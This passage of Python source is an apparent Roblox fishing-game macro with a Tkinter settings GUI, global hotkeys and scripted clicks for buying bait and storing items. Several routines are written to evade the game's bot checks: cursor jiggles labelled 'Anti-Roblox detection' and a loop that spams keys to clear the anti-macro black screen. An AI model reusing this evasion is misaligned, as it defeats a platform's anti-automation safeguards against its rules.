        right_point_frame.pack(fill="x", pady=6)
        
        self.right_point_button = ttk.Button(right_point_frame, text="Set Right Point", 
                                            command=self.set_right_point, width=20)
        self.right_point_button.pack(side="left", padx=8)
        
        self.right_point_label = ttk.Label(right_point_frame, text="Not Set", 
                                          font=("Segoe UI", 9), foreground="#ef4444")
        if self.right_point:
            self.right_point_label.config(text=f"X: {self.right_point['x']}, Y: {self.right_point['y']}", 
                                         foreground="#10b981")
        self.right_point_label.pack(side="left", padx=8)
        
        # Loops Per Purchase
        loops_frame = ttk.Frame(self.auto_buy_section)
        loops_frame.pack(fill="x", pady=6)
        ttk.Label(loops_frame, text="Loops Per Purchase:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.loops_per_purchase_var = tk.IntVar(value=self.loops_per_purchase)
        loops_spinbox = ttk.Spinbox(loops_frame, from_=1, to=1000, increment=1, 
                                   textvariable=self.loops_per_purchase_var, width=10)
        loops_spinbox.pack(side="left", padx=8)
        loops_spinbox.bind('<Return>', lambda e: self.update_loops_per_purchase())
        loops_spinbox.bind('<FocusOut>', lambda e: self.update_loops_per_purchase())
        
        # Auto Store Devil Fruit checkbox
        self.auto_store_devil_fruit_var = tk.BooleanVar(value=self.auto_store_devil_fruit)
        auto_store_checkbox = ttk.Checkbutton(gen_scrollable_frame, text="Auto Store Devil Fruit", 
                                             variable=self.auto_store_devil_fruit_var,
                                             command=self.toggle_auto_store_section)
        auto_store_checkbox.pack(padx=5, pady=8, anchor="w")
        
        # Auto Store Devil Fruit section (collapsible)
        self.auto_store_section = ttk.LabelFrame(gen_scrollable_frame, text="🍎 Auto Store Devil Fruit Settings", padding=18)
        if self.auto_store_devil_fruit:
            self.auto_store_section.pack(fill="x", padx=8, pady=10)
        
        # Store Fruit Point
        store_fruit_point_frame = ttk.Frame(self.auto_store_section)
        store_fruit_point_frame.pack(fill="x", pady=4)
        
        self.store_fruit_point_button = ttk.Button(store_fruit_point_frame, text="Set Store Fruit Point", 
                                                   command=self.set_store_fruit_point, width=20)
        self.store_fruit_point_button.pack(side="left", padx=8)
        
        self.store_fruit_point_label = ttk.Label(store_fruit_point_frame, text="Not Set", 
                                                 font=("Segoe UI", 9), foreground="#ef4444")
        if self.store_fruit_point:
            self.store_fruit_point_label.config(text=f"X: {self.store_fruit_point['x']}, Y: {self.store_fruit_point['y']}", 
                                               foreground="#10b981")
        self.store_fruit_point_label.pack(side="left", padx=8)
        
        # Devil Fruit Hotkey
        devil_fruit_hotkey_frame = ttk.Frame(self.auto_store_section)
        devil_fruit_hotkey_frame.pack(fill="x", pady=6)
        ttk.Label(devil_fruit_hotkey_frame, text="Devil Fruit Hotkey:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.devil_fruit_hotkey_var = tk.StringVar(value=self.devil_fruit_hotkey)
        devil_fruit_hotkey_dropdown = ttk.Combobox(devil_fruit_hotkey_frame, textvariable=self.devil_fruit_hotkey_var, 
                                                   values=["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"], 
                                                   state="readonly", width=10)
        devil_fruit_hotkey_dropdown.pack(side="left", padx=8)
        devil_fruit_hotkey_dropdown.bind('<<ComboboxSelected>>', lambda e: self.update_devil_fruit_hotkey())
        
        # Auto Select Top Bait checkbox
        self.auto_select_top_bait_var = tk.BooleanVar(value=self.auto_select_top_bait)
        auto_select_bait_checkbox = ttk.Checkbutton(gen_scrollable_frame, text="Auto Select Top Bait", 
                                                    variable=self.auto_select_top_bait_var,
                                                    command=self.toggle_auto_select_bait_section)
        auto_select_bait_checkbox.pack(padx=5, pady=8, anchor="w")
        
        # Auto Select Top Bait section (collapsible)
        self.auto_select_bait_section = ttk.LabelFrame(gen_scrollable_frame, text="🪝 Auto Select Top Bait Settings", padding=18)
        if self.auto_select_top_bait:
            self.auto_select_bait_section.pack(fill="x", padx=8, pady=10)
        
        # Bait Point
        bait_point_frame = ttk.Frame(self.auto_select_bait_section)
        bait_point_frame.pack(fill="x", pady=4)
        
        self.bait_point_button = ttk.Button(bait_point_frame, text="Set Bait Point", 
                                           command=self.set_bait_point, width=20)
        self.bait_point_button.pack(side="left", padx=8)
        
        self.bait_point_label = ttk.Label(bait_point_frame, text="Not Set", 
                                         font=("Segoe UI", 9), foreground="#ef4444")
        if self.bait_point:
            self.bait_point_label.config(text=f"X: {self.bait_point['x']}, Y: {self.bait_point['y']}", 
                                        foreground="#10b981")
        self.bait_point_label.pack(side="left", padx=8)
        
        # Separator before Advanced
        ttk.Separator(gen_scrollable_frame, orient="horizontal").pack(fill="x", pady=12)
        
        # Advanced Settings Toggle Button
        self.advanced_expanded = False
        self.advanced_toggle_button = ttk.Button(gen_scrollable_frame, text="⚙️ ▶ Advanced Settings", 
                                                 command=self.toggle_advanced_section, width=28)
        self.advanced_toggle_button.pack(padx=8, pady=12, anchor="w")
        
        # Advanced Settings Section (collapsible, moved from "Literally Everything Else" tab)
        self.advanced_section = ttk.Frame(gen_scrollable_frame)
        
        # Create scrollable frame for Advanced settings
        adv_canvas_frame = ttk.Frame(self.advanced_section)
        adv_canvas_frame.pack(fill="both", expand=True, padx=5, pady=5)
        
        adv_canvas = tk.Canvas(adv_canvas_frame, highlightthickness=0, bg='#2d1b3d')
        adv_scrollbar = ttk.Scrollbar(adv_canvas_frame, orient="vertical", command=adv_canvas.yview)
        adv_scrollable_frame = ttk.Frame(adv_canvas)
        
        adv_scrollable_frame.bind(
            "<Configure>",
            lambda e: adv_canvas.configure(scrollregion=adv_canvas.bbox("all"))
        )
        
        adv_canvas_window = adv_canvas.create_window((0, 0), window=adv_scrollable_frame, anchor="nw")
        adv_canvas.configure(yscrollcommand=adv_scrollbar.set)
        
        # Update canvas window width to fill canvas
        def configure_adv_canvas_window(event):
            canvas_width = event.width
            adv_canvas.itemconfig(adv_canvas_window, width=canvas_width)
        adv_canvas.bind('<Configure>', configure_adv_canvas_window)
        
        adv_canvas.pack(side="left", fill="both", expand=True)
        adv_scrollbar.pack(side="right", fill="y")
        
        # Warning label
        warning_label = ttk.Label(adv_scrollable_frame, text="⚠️ ADVANCED SETTINGS - MODIFY WITH CAUTION ⚠️",
                                 font=("Segoe UI", 12, "bold"), foreground="#f59e0b")
        warning_label.pack(pady=12)
        
        # Roblox Focus Timing
        focus_frame = ttk.LabelFrame(adv_scrollable_frame, text="Roblox Window Focus", padding=15)
        focus_frame.pack(fill="x", padx=5, pady=8)
        
        self.create_advanced_setting(focus_frame, "Roblox Focus Delay (s):", "roblox_focus_delay", 0.0, 5.0, 0.1,
                                     "Time to wait after focusing Roblox window before continuing")
        self.create_advanced_setting(focus_frame, "Post-Focus Extra Delay (s):", "roblox_post_focus_delay", 0.0, 5.0, 0.1,
                                     "Additional delay after Roblox window is focused (for stability)")
        
        # Pre-Cast Bait Purchase Delays
        bait_frame = ttk.LabelFrame(adv_scrollable_frame, text="🛒 Auto Buy Bait Delays", padding=18)
        bait_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(bait_frame, "Press 'E' Delay (s):", "pre_cast_e_delay", 0.0, 10.0, 0.1,
                                     "Wait time after pressing 'E' to open shop")
        self.create_advanced_setting(bait_frame, "Click Delay (s):", "pre_cast_click_delay", 0.0, 10.0, 0.1,
                                     "Wait time between each click in bait purchase sequence")
        self.create_advanced_setting(bait_frame, "Type Number Delay (s):", "pre_cast_type_delay", 0.0, 10.0, 0.1,
                                     "Wait time after typing bait quantity")
        self.create_advanced_setting(bait_frame, "Anti-Detect Micro Delay (s):", "pre_cast_anti_detect_delay", 0.0, 1.0, 0.01,
                                     "Tiny delay for anti-Roblox detection mouse movement (0.05 = 50ms)")
        
        # Store Devil Fruit Delays
        fruit_frame = ttk.LabelFrame(adv_scrollable_frame, text="🍎 Auto Store Devil Fruit Delays", padding=18)
        fruit_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(fruit_frame, "Hotkey Press Delay (s):", "store_fruit_hotkey_delay", 0.0, 5.0, 0.1,
                                     "Wait time after pressing devil fruit hotkey")
        self.create_advanced_setting(fruit_frame, "Click Store Point Delay (s):", "store_fruit_click_delay", 0.0, 5.0, 0.1,
                                     "Wait time after clicking store fruit point")
        self.create_advanced_setting(fruit_frame, "First Shift Delay (s):", "store_fruit_shift_delay", 0.0, 5.0, 0.1,
                                     "Wait time after first shift press")
        self.create_advanced_setting(fruit_frame, "Backspace Delay (s):", "store_fruit_backspace_delay", 0.0, 5.0, 0.1,
                                     "Wait time after backspace press")
        
        # Auto Select Top Bait Delays
        select_bait_frame = ttk.LabelFrame(adv_scrollable_frame, text="🪝 Auto Select Top Bait Delays", padding=18)
        select_bait_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(select_bait_frame, "Bait Click Delay (s):", "auto_select_bait_delay", 0.0, 5.0, 0.1,
                                     "Wait time after clicking bait point")
        
        # Anti-Macro Detection
        antimacro_frame = ttk.LabelFrame(adv_scrollable_frame, text="🛡️ Anti-Macro Black Screen Detection", padding=18)
        antimacro_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(antimacro_frame, "Black Screen Threshold (%):", "black_screen_threshold", 0.0, 1.0, 0.05,
                                     "% of screen that must be black to trigger (0.5 = 50%)")
        self.create_advanced_setting(antimacro_frame, "Key Spam Delay (s):", "anti_macro_spam_delay", 0.0, 2.0, 0.05,
                                     "Delay between key presses when spamming to clear black screen")
        
        # Fishing Loop Delays
        fishing_delays_frame = ttk.LabelFrame(adv_scrollable_frame, text="🎣 Fishing Stage Delays", padding=18)
        fishing_delays_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(fishing_delays_frame, "Rod Selection Delay (s):", "rod_select_delay", 0.0, 5.0, 0.1,
                                     "Wait time between hotkey presses when selecting fishing rod")
        self.create_advanced_setting(fishing_delays_frame, "Cursor Anti-Detect Delay (s):", "cursor_anti_detect_delay", 0.0, 1.0, 0.01,
                                     "Tiny delay for anti-Roblox detection after cursor move (0.05 = 50ms)")
        self.create_advanced_setting(fishing_delays_frame, "Color Scan Loop Delay (s):", "scan_loop_delay", 0.0, 1.0, 0.01,
                                     "Delay between each color scan iteration (lower = faster but more CPU)")
        
        # PD Control Advanced
        pd_advanced_frame = ttk.LabelFrame(adv_scrollable_frame, text="🎯 PD Control Damping (Advanced)", padding=18)
        pd_advanced_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(pd_advanced_frame, "Approaching Damping Multiplier:", "pd_approaching_damping", 0.0, 10.0, 0.1,
                                     "Damping strength when bar is moving TOWARD target (higher = stronger brake)")
        self.create_advanced_setting(pd_advanced_frame, "Chasing Damping Multiplier:", "pd_chasing_damping", 0.0, 10.0, 0.1,
                                     "Damping strength when bar is moving AWAY from target (lower = faster chase)")
        self.create_advanced_setting(pd_advanced_frame, "Gap Tolerance Multiplier:", "gap_tolerance_multiplier", 0.0, 10.0, 0.1,
                                     "Multiplier for grouping dark gray pixels (gap_tolerance = white_height * THIS)")
        
        # State Resend Feature
        state_resend_frame = ttk.LabelFrame(adv_scrollable_frame, text="🔄 Control State Sync", padding=18)
        state_resend_frame.pack(fill="x", padx=8, pady=10)
        
        self.create_advanced_setting(state_resend_frame, "State Resend Interval (s):", "state_resend_interval", 0.0, 2.0, 0.05,
                                     "Resend mouse input every X seconds if in same state (prevents game desync)")
        
        # === Fishing Tab ===
        fishing_tab = ttk.Frame(notebook)
        notebook.add(fishing_tab, text="Fishing")
        
        # Water Point section (moved from Casting tab)
        water_point_frame = ttk.LabelFrame(fishing_tab, text="💧 Water Point", padding=18)
        water_point_frame.pack(fill="x", padx=8, pady=10)
        
        # Water Point button and coordinates display
        wp_button_frame = ttk.Frame(water_point_frame)
        wp_button_frame.pack(fill="x", pady=5)
        
        self.water_point_button = ttk.Button(wp_button_frame, text="Set Water Point", 
                                            command=self.set_water_point, width=20)
        self.water_point_button.pack(side="left", padx=8)
        
        self.water_point_label = ttk.Label(wp_button_frame, text="Not Set", 
                                          font=("Segoe UI", 9), foreground="#ef4444")
        if self.water_point:
            self.water_point_label.config(text=f"X: {self.water_point['x']}, Y: {self.water_point['y']}", 
                                         foreground="#10b981")
        self.water_point_label.pack(side="left", padx=8)
        
        # Cast Timing section (moved from Casting tab)
        timing_frame = ttk.LabelFrame(fishing_tab, text="⏱️ Cast Timing", padding=18)
        timing_frame.pack(fill="x", padx=8, pady=10)
        
        # Cast Hold Duration
        hold_duration_frame = ttk.Frame(timing_frame)
        hold_duration_frame.pack(fill="x", pady=6)
        ttk.Label(hold_duration_frame, text="Cast Hold Duration:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.cast_hold_var = tk.DoubleVar(value=self.cast_hold_duration)
        hold_spinbox = ttk.Spinbox(hold_duration_frame, from_=0.1, to=10.0, increment=0.1, textvariable=self.cast_hold_var, width=10)
        hold_spinbox.pack(side="left", padx=8)
        hold_spinbox.bind('<Return>', lambda e: self.update_cast_timing())
        hold_spinbox.bind('<FocusOut>', lambda e: self.update_cast_timing())
        ttk.Label(hold_duration_frame, text="s", font=("Segoe UI", 9)).pack(side="left", padx=4)
        
        # Recast Timeout
        recast_frame = ttk.Frame(timing_frame)
        recast_frame.pack(fill="x", pady=6)
        ttk.Label(recast_frame, text="Recast Timeout:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.recast_timeout_var = tk.DoubleVar(value=self.recast_timeout)
        recast_spinbox = ttk.Spinbox(recast_frame, from_=1.0, to=120.0, increment=1.0, textvariable=self.recast_timeout_var, width=10)
        recast_spinbox.pack(side="left", padx=8)
        recast_spinbox.bind('<Return>', lambda e: self.update_cast_timing())
        recast_spinbox.bind('<FocusOut>', lambda e: self.update_cast_timing())
        ttk.Label(recast_frame, text="s", font=("Segoe UI", 9)).pack(side="left", padx=4)
        
        # PD Control Parameters section
        pd_frame = ttk.LabelFrame(fishing_tab, text="🎯 PD Control Parameters", padding=18)
        pd_frame.pack(fill="x", padx=8, pady=10)
        
        # KP parameter
        kp_frame = ttk.Frame(pd_frame)
        kp_frame.pack(fill="x", pady=4)
        ttk.Label(kp_frame, text="Kp (Proportional):", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.kp_var = tk.DoubleVar(value=self.kp)
        kp_spinbox = ttk.Spinbox(kp_frame, from_=0.0, to=5.0, increment=0.1, textvariable=self.kp_var, width=10)
        kp_spinbox.pack(side="left", padx=8)
        kp_spinbox.bind('<Return>', lambda e: self.update_pd_params())
        kp_spinbox.bind('<FocusOut>', lambda e: self.update_pd_params())
        
        # KD parameter
        kd_frame = ttk.Frame(pd_frame)
        kd_frame.pack(fill="x", pady=6)
        ttk.Label(kd_frame, text="Kd (Derivative):", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.kd_var = tk.DoubleVar(value=self.kd)
        kd_spinbox = ttk.Spinbox(kd_frame, from_=0.0, to=2.0, increment=0.1, textvariable=self.kd_var, width=10)
        kd_spinbox.pack(side="left", padx=8)
        kd_spinbox.bind('<Return>', lambda e: self.update_pd_params())
        kd_spinbox.bind('<FocusOut>', lambda e: self.update_pd_params())
        
        # PD Clamp parameter
        clamp_frame = ttk.Frame(pd_frame)
        clamp_frame.pack(fill="x", pady=6)
        ttk.Label(clamp_frame, text="PD Clamp:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.pd_clamp_var = tk.DoubleVar(value=self.pd_clamp)
        clamp_spinbox = ttk.Spinbox(clamp_frame, from_=0.1, to=5.0, increment=0.1, textvariable=self.pd_clamp_var, width=10)
        clamp_spinbox.pack(side="left", padx=8)
        clamp_spinbox.bind('<Return>', lambda e: self.update_pd_params())
        clamp_spinbox.bind('<FocusOut>', lambda e: self.update_pd_params())
        
        # Fish End Delay section
        delay_frame = ttk.LabelFrame(fishing_tab, text="⏰ Timing", padding=18)
        delay_frame.pack(fill="x", padx=8, pady=10)
        
        # Fish End Delay parameter
        fish_delay_frame = ttk.Frame(delay_frame)
        fish_delay_frame.pack(fill="x", pady=6)
        ttk.Label(fish_delay_frame, text="Fish End Delay:", width=20, anchor="w", font=("Segoe UI", 10)).pack(side="left", padx=8)
        self.fish_end_delay_var = tk.DoubleVar(value=self.fish_end_delay)
        fish_delay_spinbox = ttk.Spinbox(fish_delay_frame, from_=0.0, to=10.0, increment=0.1, textvariable=self.fish_end_delay_var, width=10)
        fish_delay_spinbox.pack(side="left", padx=8)
        fish_delay_spinbox.bind('<Return>', lambda e: self.update_fish_timing())
        fish_delay_spinbox.bind('<FocusOut>', lambda e: self.update_fish_timing())
        ttk.Label(fish_delay_frame, text="s", font=("Segoe UI", 9)).pack(side="left", padx=4)
        
        # === Discord Tab ===
        discord_tab = ttk.Frame(notebook)
        notebook.add(discord_tab, text="💬 Discord")
        
        # Create centered container for Discord content
        discord_container = ttk.Frame(discord_tab)
        discord_container.pack(fill=tk.BOTH, expand=True)
        
        # Discord icon and title frame
        discord_header = ttk.Frame(discord_container)
        discord_header.pack(pady=60)
        
        # Discord icon (using emoji/unicode)
        discord_icon_label = ttk.Label(discord_header, text="💬", 
                                       font=("Segoe UI", 64))
        discord_icon_label.pack(pady=(0, 20))
        
        # Title
        discord_title = ttk.Label(discord_header, text="Join Our Discord Server", 
                                 font=("Segoe UI", 18, "bold"),
                                 foreground="#c4b5fd")
        discord_title.pack(pady=(0, 10))
        
        # Description
        discord_desc = ttk.Label(discord_header, 
                                text="Connect with the community, get support, and stay updated!", 
                                font=("Segoe UI", 11),
                                foreground="#d4b8f8")
        discord_desc.pack(pady=(0, 40))
        
        # Discord button frame
        discord_button_frame = ttk.Frame(discord_container)
        discord_button_frame.pack(pady=20)
        
        # Discord button with modern styling
        self.discord_button = ttk.Button(discord_button_frame, 
                                        text="🔗 Join Discord Server", 
                                        command=self.open_discord,
                                        width=30)
        self.discord_button.pack(pady=10)
    
    def open_discord(self):
        """Open Discord server link in browser"""
        discord_link = "https://discord.gg/je6ss8w2kT"  # Replace with actual Discord link
        webbrowser.open(discord_link)
    
    def create_advanced_setting(self, parent, label_text, var_name, min_val, max_val, increment, description):
        """Helper to create a labeled spinbox with description for advanced settings"""
        container = ttk.Frame(parent)
        container.pack(fill="x", pady=3)
        
        # Label
        label_frame = ttk.Frame(container)
        label_frame.pack(side="left", fill="x", expand=True)
        ttk.Label(label_frame, text=label_text, width=30, anchor="w").pack(side="left", padx=8)
        
        # Spinbox
        var = tk.DoubleVar(value=getattr(self, var_name))
        setattr(self, f"{var_name}_var", var)
        spinbox = ttk.Spinbox(container, from_=min_val, to=max_val, increment=increment, 
                             textvariable=var, width=10)
        spinbox.pack(side="left", padx=8)
        spinbox.bind('<Return>', lambda e: self.update_advanced_setting(var_name))
        spinbox.bind('<FocusOut>', lambda e: self.update_advanced_setting(var_name))
        
        # Description label (smaller, gray)
        desc_label = ttk.Label(parent, text=f"    ↳ {description}", 
                              font=("Segoe UI", 8), foreground="#9ca3af")
        desc_label.pack(fill="x", padx=24, pady=(0, 8))
    
    def update_advanced_setting(self, var_name):
        """Update an advanced setting from its GUI variable"""
        var = getattr(self, f"{var_name}_var")
        setattr(self, var_name, var.get())
        self.save_settings()
        print(f"Advanced setting updated: {var_name} = {var.get()}")
    
    def create_compact_hotkey_row(self, parent, label_text, key, callback):
        """Create a compact hotkey row with label, hotkey, and rebind button"""
        row_frame = ttk.Frame(parent)
        row_frame.pack(fill="x", pady=6)
        
        # Label
        label = ttk.Label(row_frame, text=label_text, font=("Segoe UI", 11), width=14, anchor="w")
        label.pack(side="left", padx=8)
        
        # Hotkey display
        hotkey_display = ttk.Label(row_frame, text=self.hotkeys[key].upper(), 
                                   font=("Segoe UI", 11, "bold"), foreground="#a855f7", width=8)
        hotkey_display.pack(side="left", padx=8)
        self.hotkey_displays[key] = hotkey_display
        
        # Rebind button
        rebind_button = ttk.Button(row_frame, text="Rebind", 
                                  command=lambda: self.start_rebind(key),
                                  width=12)
        rebind_button.pack(side="left", padx=8)
    
    def start_rebind(self, key):
        """Start listening for a new hotkey"""
        self.is_rebinding = key
        
        try:
            # Remove old hotkey
            keyboard.remove_hotkey(self.hotkeys[key])
        except:
            pass
        
        # Listen for one key
        def on_key_event(event):
            if self.is_rebinding == key:
                new_hotkey = event.name.lower()
                self.hotkeys[key] = new_hotkey
                self.hotkey_displays[key].config(text=new_hotkey.upper())
                self.save_settings()
                self.is_rebinding = None
                
                # Re-register the hotkey
                self.register_hotkey(key)
        
        keyboard.on_release(on_key_event, suppress=False)
    
    def setup_hotkeys(self):
        """Setup all hotkey bindings"""
        for key in self.hotkeys.keys():
            self.register_hotkey(key)
    
    def register_hotkey(self, key):
        """Register a single hotkey"""
        if key == "start_stop":
            keyboard.add_hotkey(self.hotkeys[key], self.toggle_macro)
        elif key == "change_area":
            keyboard.add_hotkey(self.hotkeys[key], self.change_area)
        elif key == "exit":
            keyboard.add_hotkey(self.hotkeys[key], self.force_exit)
    
    def toggle_macro(self):
        """Toggle the macro on/off"""
        # Don't allow starting if area selector is active
        if not self.is_running and self.area_selector_active:
            print("Cannot start macro while area selector is active")
            return
        
        self.is_running = not self.is_running
        
        if self.is_running:
            self.status_label.config(text="● Status: Running", foreground="#10b981")
            # Show outline of mss area
            self.show_outline_overlay()
            # Minimize GUI to background
            self.root.iconify()
            print("GUI minimized to background")
            # Reset Roblox focus flag when starting
            self.has_focused_roblox = False
            # Start main loop in a separate thread
            if self.main_loop_thread is None or not self.main_loop_thread.is_alive():
                self.main_loop_thread = threading.Thread(target=self.main_loop, daemon=True)
                self.main_loop_thread.start()
        else:
            self.status_label.config(text="● Status: Stopped", foreground="#ef4444")
            # Hide outline overlay
            self.hide_outline_overlay()
            # Restore GUI window
            self.root.deiconify()
            print("GUI restored")
    
    def pre_cast(self):
        """Stage 1: Pre-cast - Prepare and cast the fishing rod"""
        # Focus on Roblox window (only once per macro session)
        if not self.has_focused_roblox:
            try:
                import win32gui
                import win32con
                
                def find_roblox_window(hwnd, windows):
                    if win32gui.IsWindowVisible(hwnd):
                        title = win32gui.GetWindowText(hwnd)
                        if "Roblox" in title:
                            windows.append(hwnd)
                
                windows = []
                win32gui.EnumWindows(find_roblox_window, windows)
                
                if windows:
                    # Focus the first Roblox window found
                    win32gui.SetForegroundWindow(windows[0])
                    time.sleep(self.roblox_focus_delay)  # Small delay to ensure window is focused
                    print("Focused on Roblox window")
                    self.has_focused_roblox = True
                    time.sleep(self.roblox_post_focus_delay)  # Additional delay after focusing
                else:
                    print("Warning: No Roblox window found")
            except Exception as e:
                print(f"Could not focus Roblox window: {e}")
        
        # Check if macro was stopped
        if not self.is_running:
            return False
        
        # Auto Buy Common Bait sequence (with loop counter)
        if self.auto_buy_common_bait:
            # Check if it's time to purchase (first run or counter reached)
            if self.bait_purchase_loop_counter == 0 or self.bait_purchase_loop_counter >= self.loops_per_purchase:
                print(f"=== Auto Buy Common Bait: Starting (Loop: {self.bait_purchase_loop_counter}/{self.loops_per_purchase}) ===")
                
                # Check if all required points are set
                if not self.left_point or not self.middle_point or not self.right_point:
                    print("Warning: Auto Buy Common Bait enabled but not all points are set!")
                    print(f"  Left Point: {'SET' if self.left_point else 'NOT SET'}")
                    print(f"  Middle Point: {'SET' if self.middle_point else 'NOT SET'}")
                    print(f"  Right Point: {'SET' if self.right_point else 'NOT SET'}")
                else:
                    # 1) Press 'e'
                    keyboard.press_and_release('e')
                    print("  Pressed 'e'")
                    time.sleep(self.pre_cast_e_delay)
                    if not self.is_running:
                        return False
                    
                    # 2) Click left point
                    ctypes.windll.user32.SetCursorPos(self.left_point['x'], self.left_point['y'])
                    time.sleep(self.pre_cast_anti_detect_delay)
                    ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                    time.sleep(self.pre_cast_anti_detect_delay)
                    pyautogui.mouseDown()
                    pyautogui.mouseUp()
                    print(f"  Clicked Left Point: X={self.left_point['x']}, Y={self.left_point['y']}")
                    time.sleep(self.pre_cast_click_delay)
                    if not self.is_running:
                        return False
                    
                    # 3) Click middle point
                    ctypes.windll.user32.SetCursorPos(self.middle_point['x'], self.middle_point['y'])
                    time.sleep(self.pre_cast_anti_detect_delay)
                    ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                    time.sleep(self.pre_cast_anti_detect_delay)
                    pyautogui.mouseDown()
                    pyautogui.mouseUp()
                    print(f"  Clicked Middle Point: X={self.middle_point['x']}, Y={self.middle_point['y']}")
                    time.sleep(self.pre_cast_click_delay)
                    if not self.is_running:
                        return False
                    
                    # 4) Type number (loops_per_purchase)
                    keyboard.write(str(self.loops_per_purchase))
                    print(f"  Typed number: {self.loops_per_purchase}")
                    time.sleep(self.pre_cast_type_delay)
                    if not self.is_running:
                        return False
                    
                    # 5) Click left point
                    ctypes.windll.user32.SetCursorPos(self.left_point['x'], self.left_point['y'])
                    time.sleep(self.pre_cast_anti_detect_delay)
                    ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                    time.sleep(self.pre_cast_anti_detect_delay)
                    pyautogui.mouseDown()
                    pyautogui.mouseUp()
                    print(f"  Clicked Left Point: X={self.left_point['x']}, Y={self.left_point['y']}")
                    time.sleep(self.pre_cast_click_delay)
                    if not self.is_running:
                        return False
                    
                    # 6) Click right point
                    ctypes.windll.user32.SetCursorPos(self.right_point['x'], self.right_point['y'])
                    time.sleep(self.pre_cast_anti_detect_delay)
                    ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                    time.sleep(self.pre_cast_anti_detect_delay)
                    pyautogui.mouseDown()
                    pyautogui.mouseUp()
                    print(f"  Clicked Right Point: X={self.right_point['x']}, Y={self.right_point['y']}")
                    time.sleep(self.pre_cast_click_delay)
                    if not self.is_running:
                        return False
                    
                    # 7) Click middle point
                    ctypes.windll.user32.SetCursorPos(self.middle_point['x'], self.middle_point['y'])
                    time.sleep(self.pre_cast_anti_detect_delay)
                    ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                    time.sleep(self.pre_cast_anti_detect_delay)
                    pyautogui.mouseDown()
                    pyautogui.mouseUp()
                    print(f"  Clicked Middle Point: X={self.middle_point['x']}, Y={self.middle_point['y']}")
                    time.sleep(self.pre_cast_click_delay)
                    
                    print("=== Auto Buy Common Bait: Complete ===")
                
                # Reset counter after purchase
                self.bait_purchase_loop_counter = 1
            else:
                # Increment counter
                self.bait_purchase_loop_counter += 1
                print(f"Auto Buy Common Bait: Skipping (Loop: {self.bait_purchase_loop_counter}/{self.loops_per_purchase})")
        
        # Check if macro was stopped
        if not self.is_running:
            return False
        
        # Auto Store Devil Fruit sequence
        if self.auto_store_devil_fruit:
            print("=== Auto Store Devil Fruit: Starting ===")
            
            # Check if store fruit point is set
            if not self.store_fruit_point:
                print("Warning: Auto Store Devil Fruit enabled but Store Fruit Point not set!")
            else:
                # 1) Press devil fruit hotkey to select it
                keyboard.press_and_release(self.devil_fruit_hotkey)
                print(f"  Pressed Devil Fruit Hotkey: {self.devil_fruit_hotkey}")
                time.sleep(self.store_fruit_hotkey_delay)
                if not self.is_running:
                    return False
                
                # 2) Click store fruit point
                ctypes.windll.user32.SetCursorPos(self.store_fruit_point['x'], self.store_fruit_point['y'])
                time.sleep(self.pre_cast_anti_detect_delay)
                ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                time.sleep(self.pre_cast_anti_detect_delay)
                pyautogui.mouseDown()
                pyautogui.mouseUp()
                print(f"  Clicked Store Fruit Point: X={self.store_fruit_point['x']}, Y={self.store_fruit_point['y']}")
                time.sleep(self.store_fruit_click_delay)
                if not self.is_running:
                    return False
                
                # 3) Press shift
                keyboard.press_and_release('shift')
                print("  Pressed Shift")
                time.sleep(self.store_fruit_shift_delay)
                if not self.is_running:
                    return False
                
                # 4) Press backspace
                keyboard.press_and_release('backspace')
                print("  Pressed Backspace")
                time.sleep(self.store_fruit_backspace_delay)
                if not self.is_running:
                    return False
                
                # 5) Press shift
                keyboard.press_and_release('shift')
                print("  Pressed Shift")
                
                print("=== Auto Store Devil Fruit: Complete ===")
        
        return True  # Return False to restart from beginning
    
    def check_black_screen(self):
        """Check if at least half of the screen is black (0, 0, 0) - anti-macro detection"""
        with mss.mss() as sct:
            monitor = {
                "top": self.area_box["y1"],
                "left": self.area_box["x1"],
                "width": self.area_box["x2"] - self.area_box["x1"],
                "height": self.area_box["y2"] - self.area_box["y1"]
            }
            screenshot = sct.grab(monitor)
            img = np.array(screenshot)
        
        # Check for black color (0, 0, 0)
        black_mask = (
            (img[:, :, 2] == 0) &  # Red
            (img[:, :, 1] == 0) &  # Green
            (img[:, :, 0] == 0)    # Blue
        )
        
        # Count black pixels
        black_pixel_count = np.sum(black_mask)
        total_pixels = img.shape[0] * img.shape[1]
        black_percentage = black_pixel_count / total_pixels
        
        # Return True if threshold is exceeded
        return black_percentage >= self.black_screen_threshold
    
    def handle_anti_macro_screen(self):
        """Handle anti-macro black screen by spamming anything_else_hotkey"""
        print("⚠️ Anti-macro black screen detected! Spamming hotkey...")
        
        while self.is_running:
            # Check if screen is still black
            if not self.check_black_screen():
                print("✓ Black screen cleared! Restarting from beginning...")
                return True  # Signal to restart from beginning
            
            # Spam anything_else_hotkey
            keyboard.press_and_release(self.anything_else_hotkey)
            print(f"  Pressed {self.anything_else_hotkey}")
            time.sleep(self.anti_macro_spam_delay)  # delay
        
        return False  # is_running became False
    
    def waiting(self):
        """Stage 2: Waiting - Wait for fish to bite"""
        # Ensure rod is selected by pressing hotkeys
        keyboard.press_and_release(self.anything_else_hotkey)
